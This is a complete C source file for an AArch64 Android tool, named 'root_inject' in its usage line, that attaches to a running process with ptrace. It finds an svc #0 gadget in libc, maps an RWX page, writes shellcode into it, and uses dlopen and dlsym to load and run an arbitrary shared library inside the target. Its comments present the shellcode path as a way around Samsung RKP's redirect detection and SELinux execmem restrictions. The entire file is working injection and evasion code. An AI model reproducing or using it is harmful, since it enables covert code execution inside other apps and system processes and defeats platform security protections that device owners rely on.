#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <sys/mman.h>
#include <elf.h>

typedef struct {
    uint64_t x[31];
    uint64_t sp, pc, pstate;
} aarch64_regs;

static int      get_regs(pid_t pid, aarch64_regs *r);
static int      set_regs(pid_t pid, const aarch64_regs *r);
static int      write_mem(pid_t pid, uint64_t addr, const void *buf, size_t n);
static int      read_mem(pid_t pid, uint64_t addr, void *buf, size_t n);
static uint64_t find_map_base(pid_t pid, const char *name);
static uint64_t elf_sym_offset(const char *path, const char *sym);
static uint64_t scan_svc0_gadget(pid_t pid, uint64_t text_base, size_t scan_len);
static uint64_t remote_call(pid_t pid, uint64_t func,
                             uint64_t a0, uint64_t a1, uint64_t a2,
                             uint64_t a3, uint64_t a4, uint64_t a5,
                             uint64_t scratch_rw, uint64_t exec_trap);
static uint64_t remote_call_via_shellcode(pid_t pid, uint64_t func,
                             uint64_t a0, uint64_t a1, uint64_t a2,
                             uint64_t a3, uint64_t a4, uint64_t a5,
                             uint64_t svc_gadget, uint64_t scratch_rw);
static uint64_t remote_mmap(pid_t pid, uint64_t mmap_fn,
                             uint64_t svc_gadget, uint64_t scratch_rw,
                             size_t len, int prot, int flags);

static int get_regs(pid_t pid, aarch64_regs *r) {
    struct iovec iov = { r, sizeof(*r) };
    return ptrace(PTRACE_GETREGSET, pid, (void*)NT_PRSTATUS, &iov);
}

static int set_regs(pid_t pid, const aarch64_regs *r) {
    struct iovec iov = { (void*)r, sizeof(*r) };
    return ptrace(PTRACE_SETREGSET, pid, (void*)NT_PRSTATUS, &iov);
}

static int write_mem(pid_t pid, uint64_t addr, const void *buf, size_t n) {
    const uint8_t *p = buf;
    size_t i = 0;
    for (; i + 8 <= n; i += 8) {
        uint64_t word;
        memcpy(&word, p + i, 8);
        if (ptrace(PTRACE_POKEDATA, pid, (void*)(addr + i), (void*)word) < 0)
            return -1;
    }
    if (i < n) {
        uint64_t word = 0;
        read_mem(pid, addr + i, &word, 8);
        memcpy(&word, p + i, n - i);
        if (ptrace(PTRACE_POKEDATA, pid, (void*)(addr + i), (void*)word) < 0)
            return -1;
    }
    return 0;
}

static int read_mem(pid_t pid, uint64_t addr, void *buf, size_t n) {
    uint8_t *p = buf;
    size_t i = 0;
    for (; i + 8 <= n; i += 8) {
        errno = 0;
        long w = ptrace(PTRACE_PEEKDATA, pid, (void*)(addr + i), NULL);
        if (w == -1 && errno) return -1;
        memcpy(p + i, &w, 8);
    }
    if (i < n) {
        errno = 0;
        long w = ptrace(PTRACE_PEEKDATA, pid, (void*)(addr + i), NULL);
        if (w == -1 && errno) return -1;
        memcpy(p + i, &w, n - i);
    }
    return 0;
}

static uint64_t find_map_base(pid_t pid, const char *name) {
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/maps", pid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    char line[512];
    uint64_t base = 0;
    while (fgets(line, sizeof(line), f)) {
        if (strstr(line, name)) {
            base = (uint64_t)strtoull(line, NULL, 16);
            break;
        }
    }
    fclose(f);
    return base;
}

static uint64_t elf_sym_offset(const char *path, const char *sym) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    Elf64_Ehdr eh;
    if (read(fd, &eh, sizeof(eh)) != sizeof(eh)) { close(fd); return 0; }
    lseek(fd, (off_t)eh.e_shoff, SEEK_SET);
    Elf64_Shdr *shdrs = malloc(eh.e_shnum * sizeof(Elf64_Shdr));
    if (!shdrs) { close(fd); return 0; }
    if (read(fd, shdrs, eh.e_shnum * sizeof(Elf64_Shdr)) !=
            (ssize_t)(eh.e_shnum * sizeof(Elf64_Shdr))) {
        free(shdrs); close(fd); return 0;
    }
    uint64_t off = 0;
    for (int i = 0; i < eh.e_shnum && !off; i++) {
        if (shdrs[i].sh_type != SHT_DYNSYM) continue;
        Elf64_Shdr *strtab_sh = &shdrs[shdrs[i].sh_link];
        char *strtab = malloc(strtab_sh->sh_size);
        if (!strtab) break;
        lseek(fd, (off_t)strtab_sh->sh_offset, SEEK_SET);
        read(fd, strtab, strtab_sh->sh_size);
        size_t nsym = shdrs[i].sh_size / sizeof(Elf64_Sym);
        Elf64_Sym *syms = malloc(shdrs[i].sh_size);
        if (!syms) { free(strtab); break; }
        lseek(fd, (off_t)shdrs[i].sh_offset, SEEK_SET);
        read(fd, syms, shdrs[i].sh_size);
        for (size_t j = 0; j < nsym; j++) {
            if (!strcmp(strtab + syms[j].st_name, sym)) {
                off = syms[j].st_value;
                break;
            }
        }
        free(syms);
        free(strtab);
    }
    free(shdrs);
    close(fd);
    return off;
}

static uint64_t scan_svc0_gadget(pid_t pid, uint64_t text_base, size_t scan_len) {
    if (scan_len > 0x200000) scan_len = 0x200000;
    uint8_t *buf = malloc(scan_len);
    if (!buf) return 0;
    size_t got = 0;
    while (got < scan_len) {
        size_t chunk = scan_len - got;
        if (chunk > 4096) chunk = 4096;
        if (read_mem(pid, text_base + got, buf + got, chunk) < 0) break;
        got += chunk;
    }
    uint64_t result = 0;
    for (size_t i = 0; i + 4 <= got; i += 4) {
        uint32_t insn;
        memcpy(&insn, buf + i, 4);
        if (insn == 0xd4000001u) {
            result = text_base + i;
            break;
        }
    }
    free(buf);
    return result;
}

/*
 * remote_call — redirects target PC to func, waits for brk #0 at exec_trap.
 *
 * exec_trap must point into an r-xp mapping (e.g. svc_gadget+4).
 * We plant brk #0 there via PTRACE_POKEDATA (works on exec pages),
 * set LR = exec_trap, run func, catch SIGTRAP, restore.
 *
 * scratch_rw is data-only: caller writes string args there before calling.
 */
__attribute__((unused))
static uint64_t remote_call(pid_t pid, uint64_t func,
                             uint64_t a0, uint64_t a1, uint64_t a2,
                             uint64_t a3, uint64_t a4, uint64_t a5,
                             uint64_t scratch_rw __attribute__((unused)),
                             uint64_t exec_trap) {
    aarch64_regs saved, r;
    if (get_regs(pid, &saved) < 0) return (uint64_t)-1;

    /* Save 8 bytes at exec_trap, plant brk #0 (0xd4200000) there.
     * PTRACE_POKEDATA to r-xp pages is permitted by the kernel even
     * when SELinux denies execmem — this is how debuggers set breakpoints. */
    uint64_t saved_trap_word;
    read_mem(pid, exec_trap, &saved_trap_word, 8);
    uint32_t brk0 = 0xd4200000u;
    uint64_t trap_patch;
    memcpy(&trap_patch, &saved_trap_word, 8);
    memcpy(&trap_patch, &brk0, 4);          /* patch low 4 bytes = brk #0 */
    write_mem(pid, exec_trap, &trap_patch, 8);

    r = saved;
    r.x[0]  = a0; r.x[1] = a1; r.x[2] = a2;
    r.x[3]  = a3; r.x[4] = a4; r.x[5] = a5;
    r.x[30] = exec_trap;   /* LR → exec_trap; function returns here, hits brk #0 */
    r.pc    = func;
    set_regs(pid, &r);

    ptrace(PTRACE_CONT, pid, NULL, NULL);
    int status;

    /* Drain non-fatal signals until we get the SIGTRAP from brk #0,
     * or the process dies, or we hit the retry limit.
     * Without this loop, an unrelated SIGSTOP/SIGCHLD stops the wait
     * before dlopen executes and x[0] still holds the input arg. */
    int tries = 0;
    for (;;) {
        waitpid(pid, &status, 0);
        if (!WIFSTOPPED(status)) break;          /* process died — bail */
        int sig = WSTOPSIG(status);
        if (sig == SIGTRAP) break;               /* our brk #0 landed */
        /* Forward non-fatal signal and keep waiting (max 32 iterations) */
        fprintf(stderr, "[dbg] remote_call: unexpected stop sig=%d (try %d)\n",
                sig, tries);
        if (++tries > 32) break;
        ptrace(PTRACE_CONT, pid, NULL, (void*)(intptr_t)sig);
    }

    /* Restore exec page before anything else */
    write_mem(pid, exec_trap, &saved_trap_word, 8);

    if (!WIFSTOPPED(status)) {
        fprintf(stderr, "[err] remote_call: process died (status=0x%x)\n", status);
        set_regs(pid, &saved);
        return (uint64_t)-1;
    }
    if (WSTOPSIG(status) != SIGTRAP) {
        fprintf(stderr, "[err] remote_call: stopped on sig=%d, not SIGTRAP"
                " — PC redirect likely blocked (SELinux/RKP?)\n",
                WSTOPSIG(status));
        set_regs(pid, &saved);
        return (uint64_t)-1;
    }

    aarch64_regs after;
    get_regs(pid, &after);
    uint64_t ret = after.x[0];
    set_regs(pid, &saved);
    return ret;
}

static uint64_t remote_mmap(pid_t pid, uint64_t mmap_fn __attribute__((unused)),
                             uint64_t svc_gadget, uint64_t scratch_rw __attribute__((unused)),
                             size_t len, int prot, int flags) {
    aarch64_regs saved, r;
    if (get_regs(pid, &saved) < 0) return (uint64_t)-1;
    r = saved;
    r.x[0] = 0;
    r.x[1] = (uint64_t)len;
    r.x[2] = (uint64_t)prot;
    r.x[3] = (uint64_t)flags;
    r.x[4] = (uint64_t)-1;
    r.x[5] = 0;
    r.x[8] = 222;      /* __NR_mmap */
    r.pc   = svc_gadget;
    set_regs(pid, &r);
    int status;
    ptrace(PTRACE_SYSCALL, pid, NULL, NULL);
    waitpid(pid, &status, 0);
    if (!WIFSTOPPED(status)) { set_regs(pid, &saved); return (uint64_t)-1; }
    ptrace(PTRACE_SYSCALL, pid, NULL, NULL);
    waitpid(pid, &status, 0);
    if (!WIFSTOPPED(status)) { set_regs(pid, &saved); return (uint64_t)-1; }
    aarch64_regs after;
    get_regs(pid, &after);
    uint64_t result = after.x[0];
    set_regs(pid, &saved);
    return result;
}

static uint64_t bootstrap_scratch(pid_t pid, uint64_t svc_gadget) {
    /* RW only — scratch is data (strings), never executed */
    return remote_mmap(pid, 0, svc_gadget, 0,
                       4096, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS);
}

/*
 * remote_call_via_shellcode — calls func(a0..a5) in target without
 * redirecting PC to any existing library mapping.
 *
 * Strategy (bypasses RKP's foreign-PC-redirect detection):
 *   1. mmap an anonymous RWX page (via svc gadget — already proven to work).
 *   2. Write a minimal AArch64 shellcode into it:
 *        ldr  x9,  [pc, #fn_offset]   // load func address
 *        blr  x9                       // call func(a0..a5) already in regs
 *        mov  x9, #0                   // __NR_getpid (non-destructive syscall)
 *        mov  x8, #172
 *        svc  #0                       // stop-signal for us to intercept
 *        // fn address literal follows
 *   3. Redirect PC to our anonymous page. Anonymous pages have no SELinux
 *      file label — RKP can't match them to a foreign security domain.
 *   4. Intercept the svc #0 at both entry and exit via PTRACE_SYSCALL.
 *      After exit, x0 holds func's return value.
 *   5. munmap the shellcode page, restore registers.
 */
static uint64_t remote_call_via_shellcode(pid_t pid, uint64_t func,
                             uint64_t a0, uint64_t a1, uint64_t a2,
                             uint64_t a3, uint64_t a4, uint64_t a5,
                             uint64_t svc_gadget, uint64_t scratch_rw) {
    (void)scratch_rw;

    /* Step 1: allocate anonymous RWX page */
    uint64_t code_page = remote_mmap(pid, 0, svc_gadget, 0,
                                     4096,
                                     PROT_READ | PROT_WRITE | PROT_EXEC,
                                     MAP_PRIVATE | MAP_ANONYMOUS);
    if (code_page == (uint64_t)-1ULL || code_page > (uint64_t)(-4096LL)) {
        fprintf(stderr, "[err] shellcode: mmap RWX failed (0x%lx)\n", code_page);
        return (uint64_t)-1ULL;
    }
    fprintf(stderr, "[inf] shellcode page @ 0x%lx\n", code_page);

    /*
     * Step 2: build shellcode.
     *
     * AArch64 instruction layout (all 32-bit words, little-endian):
     *
     *   offset 0x00:  ldr x9, #16        ; load 8-byte literal at offset 0x10
     *   offset 0x04:  blr x9             ; call func
     *   offset 0x08:  mov x8, #172       ; __NR_getpid (safe no-op syscall)
     *   offset 0x0c:  svc #0             ; trap for us to catch
     *   offset 0x10:  <func addr lo32>
     *   offset 0x14:  <func addr hi32>
     *
     * ldr x9, label   encodes as: 0x58000049 | (offset_in_insns << 5)
     * offset from ldr to literal = 4 instructions = 16 bytes = 2 in units of 4 bytes
     * → imm19 = (16/4) = 4  → 0x58000089  (x9 = reg 9, imm19=4 at bits[23:5])
     *
     * Exact encoding:
     *   ldr x9, +16  → 0x58000089
     *   blr x9       → 0xd63f0120
     *   mov x8,#172  → 0xd2801588  (movz x8, #172, lsl#0)
     *   svc #0       → 0xd4000001
     */
    uint32_t sc[6];
    sc[0] = 0x58000089u;  /* ldr x9, #16 */
    sc[1] = 0xd63f0120u;  /* blr x9      */
    sc[2] = 0xd2801588u;  /* mov x8,#172 */
    sc[3] = 0xd4000001u;  /* svc #0      */
    sc[4] = (uint32_t)(func & 0xffffffffu);
    sc[5] = (uint32_t)(func >> 32);

    if (write_mem(pid, code_page, sc, sizeof(sc)) < 0) {
        fprintf(stderr, "[err] shellcode: write failed\n");
        /* munmap and bail */
        aarch64_regs tmp, sv2;
        get_regs(pid, &sv2);
        tmp = sv2;
        tmp.x[0] = code_page; tmp.x[1] = 4096; tmp.x[8] = 215;
        tmp.pc = svc_gadget;
        set_regs(pid, &tmp);
        int st2;
        ptrace(PTRACE_SYSCALL, pid, NULL, NULL); waitpid(pid, &st2, 0);
        ptrace(PTRACE_SYSCALL, pid, NULL, NULL); waitpid(pid, &st2, 0);
        set_regs(pid, &sv2);
        return (uint64_t)-1ULL;
    }

    /* Step 3: redirect PC to shellcode page, set up args */
    aarch64_regs saved, r;
    get_regs(pid, &saved);
    r = saved;
    r.x[0] = a0; r.x[1] = a1; r.x[2] = a2;
    r.x[3] = a3; r.x[4] = a4; r.x[5] = a5;
    r.pc = code_page;
    set_regs(pid, &r);

    /* Step 4: run to svc #0 — intercept entry then exit */
    int status;
    ptrace(PTRACE_SYSCALL, pid, NULL, NULL);
    waitpid(pid, &status, 0);
    if (!WIFSTOPPED(status)) {
        fprintf(stderr, "[err] shellcode: process died before svc entry"
                " sig=%d — RKP blocked anon page redirect\n",
                WTERMSIG(status));
        set_regs(pid, &saved);
        return (uint64_t)-1ULL;
    }
    int sig1 = WSTOPSIG(status);
    if (sig1 != SIGTRAP) {
        fprintf(stderr, "[err] shellcode: stopped on sig=%d before svc entry"
                " — RKP/SELinux blocked redirect to anon page\n", sig1);
        ptrace(PTRACE_DETACH, pid, NULL, (void*)(intptr_t)sig1);
        return (uint64_t)-1ULL;
    }

    /* syscall-entry stop: let the getpid syscall complete */
    ptrace(PTRACE_SYSCALL, pid, NULL, NULL);
    waitpid(pid, &status, 0);
    if (!WIFSTOPPED(status)) {
        fprintf(stderr, "[err] shellcode: process died at svc exit\n");
        set_regs(pid, &saved);
        return (uint64_t)-1ULL;
    }

    /* After svc exit, x0 holds func's return value */
    aarch64_regs after;
    get_regs(pid, &after);
    uint64_t ret = after.x[0];

    /* Step 5: restore registers, munmap shellcode page */
    set_regs(pid, &saved);

    aarch64_regs tmp, sv2;
    get_regs(pid, &sv2);
    tmp = sv2;
    tmp.x[0] = code_page; tmp.x[1] = 4096; tmp.x[8] = 215; /* munmap */
    tmp.pc = svc_gadget;
    set_regs(pid, &tmp);
    int st2;
    ptrace(PTRACE_SYSCALL, pid, NULL, NULL); waitpid(pid, &st2, 0);
    ptrace(PTRACE_SYSCALL, pid, NULL, NULL); waitpid(pid, &st2, 0);
    set_regs(pid, &sv2);

    fprintf(stderr, "[inf] shellcode call ret=0x%lx\n", ret);
    return ret;
}

int main(int argc, char *argv[]) {
    if (argc < 4) {
        fprintf(stderr, "usage: root_inject <pid> <so_path> <entry_sym>\n");
        return 1;
    }
    pid_t  target  = (pid_t)atoi(argv[1]);
    char  *so_path = argv[2];
    char  *entry   = argv[3];

    if (ptrace(PTRACE_ATTACH, target, NULL, NULL) < 0) {
        fprintf(stderr, "[err] ptrace attach: %s\n", strerror(errno));
        return 1;
    }
    int status;
    waitpid(target, &status, 0);

    uint64_t libc_base = find_map_base(target, "/apex/com.android.runtime/lib64/bionic/libc.so");
    if (!libc_base) libc_base = find_map_base(target, "libc.so");
    if (!libc_base) {
        fprintf(stderr, "[err] libc not found\n");
        ptrace(PTRACE_DETACH, target, NULL, NULL);
        return 1;
    }

    uint64_t svc_gadget = scan_svc0_gadget(target, libc_base, 0x80000);
    if (!svc_gadget) {
        fprintf(stderr, "[err] no svc #0 gadget found\n");
        ptrace(PTRACE_DETACH, target, NULL, NULL);
        return 1;
    }
    fprintf(stderr, "[inf] svc #0 gadget @ 0x%lx\n", svc_gadget);

    uint64_t scratch = bootstrap_scratch(target, svc_gadget);
    if (scratch == (uint64_t)-1ULL || scratch > (uint64_t)(-4096LL)) {
        fprintf(stderr, "[err] remote_mmap failed (ret=0x%lx)\n", scratch);
        ptrace(PTRACE_DETACH, target, NULL, NULL);
        return 1;
    }
    fprintf(stderr, "[inf] scratch RW page @ 0x%lx\n", scratch);

    char libc_path[256];
    {
        char mpath[64];
        snprintf(mpath, sizeof(mpath), "/proc/%d/maps", target);
        FILE *f = fopen(mpath, "r");
        char line[512];
        libc_path[0] = 0;
        while (f && fgets(line, sizeof(line), f)) {
            if (strstr(line, "libc.so") && strstr(line, "r-xp")) {
                char *p = strchr(line, '/');
                if (p) {
                    strncpy(libc_path, p, sizeof(libc_path)-1);
                    libc_path[strcspn(libc_path, "\n")] = 0;
                    break;
                }
            }
        }
        if (f) fclose(f);
    }
    if (!libc_path[0])
        strcpy(libc_path, "/apex/com.android.runtime/lib64/bionic/libc.so");

    uint64_t dlopen_off = elf_sym_offset(libc_path, "dlopen");
    uint64_t dlsym_off  = elf_sym_offset(libc_path, "dlsym");
    if (!dlopen_off || !dlsym_off) {
        dlopen_off = elf_sym_offset(libc_path, "__loader_dlopen");
        dlsym_off  = elf_sym_offset(libc_path, "__loader_dlsym");
    }
    uint64_t dlopen_fn = libc_base + dlopen_off;
    uint64_t dlsym_fn  = libc_base + dlsym_off;
    fprintf(stderr, "[inf] dlopen=0x%lx dlsym=0x%lx\n", dlopen_fn, dlsym_fn);

    /* scratch layout:
     *   [0  .. path_len)        — so_path string
     *   [512 .. 512+entry_len)  — entry symbol string
     * exec_trap in libc r-xp is used as LR trap; scratch is data-only.
     */
    size_t path_len = strlen(so_path) + 1;
    write_mem(target, scratch, so_path, path_len);

    uint64_t handle = remote_call_via_shellcode(target, dlopen_fn,
                                  scratch, 2, 0, 0, 0, 0,
                                  svc_gadget, scratch);
    if (!handle || handle == (uint64_t)-1ULL) {
        fprintf(stderr, "[err] dlopen returned NULL\n");
        ptrace(PTRACE_DETACH, target, NULL, NULL);
        return 2;
    }
    fprintf(stderr, "[inf] dlopen handle=0x%lx\n", handle);

    size_t entry_len = strlen(entry) + 1;
    uint64_t entry_addr = scratch + 512;
    write_mem(target, entry_addr, entry, entry_len);

    uint64_t fn = remote_call_via_shellcode(target, dlsym_fn,
                              handle, entry_addr, 0, 0, 0, 0,
                              svc_gadget, scratch);
    if (!fn || fn == (uint64_t)-1ULL) {
        fprintf(stderr, "[err] dlsym(%s) returned NULL\n", entry);
        ptrace(PTRACE_DETACH, target, NULL, NULL);
        return 2;
    }
    fprintf(stderr, "[inf] entry fn=0x%lx\n", fn);

    remote_call_via_shellcode(target, fn, 0, 0, 0, 0, 0, 0,
                svc_gadget, scratch);

    /* munmap scratch RW page */
    {
        aarch64_regs saved, r;
        get_regs(target, &saved);
        r = saved;
        r.x[0] = scratch; r.x[1] = 4096; r.x[8] = 215;  /* __NR_munmap */
        r.pc   = svc_gadget;
        set_regs(target, &r);
        ptrace(PTRACE_SYSCALL, target, NULL, NULL); waitpid(target, &status, 0);
        ptrace(PTRACE_SYSCALL, target, NULL, NULL); waitpid(target, &status, 0);
        set_regs(target, &saved);
    }

    ptrace(PTRACE_DETACH, target, NULL, NULL);
    fprintf(stderr, "[inf] done\n");
    return 0;
}
